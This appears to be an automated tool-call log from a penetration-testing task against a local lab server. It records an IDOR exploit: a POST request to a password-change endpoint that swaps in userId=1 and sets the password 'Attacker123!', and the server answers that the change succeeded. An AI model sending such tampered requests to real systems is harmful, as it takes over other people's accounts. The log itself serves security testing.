# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Identifier**: idor_change_password_userid1
- **Call ID**: 3JGHvXoLSfR9WMqDvGsIrdz6t1d

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g'
https: auto
method: POST
post-params: oldPassword=Test123!&newPassword=Attacker123!&confirmPassword=Attacker123!&userId=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32855/api/change_password.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32855/api/change_password.php)
[info] request packet (398 bytes):
POST /api/change_password.php HTTP/1.1
Host: 127.0.0.1:32855
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g
Content-Type: application/x-www-form-urlencoded
Content-Length: 89

oldPassword=Test123%21&newPassword=Attacker123%21&confirmPassword=Attacker123%21&userId=1
[info] remote 127.0.0.1:32855 is open
[info] dns: 887ns, connect: 192.832µs, server: 137.576299ms, total: 138.410501ms
[info] response: HTTP/1.1 200 OK (body size: 60)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-2596795416.txt
[info] response packet (310 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:25:15 GMT
Server: Apache/2.4.41 (Ubuntu)
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: application/json
Content-Length: 60


{"success":true,"message":"Password changed successfully."}
``````````

## STDERR

(empty)
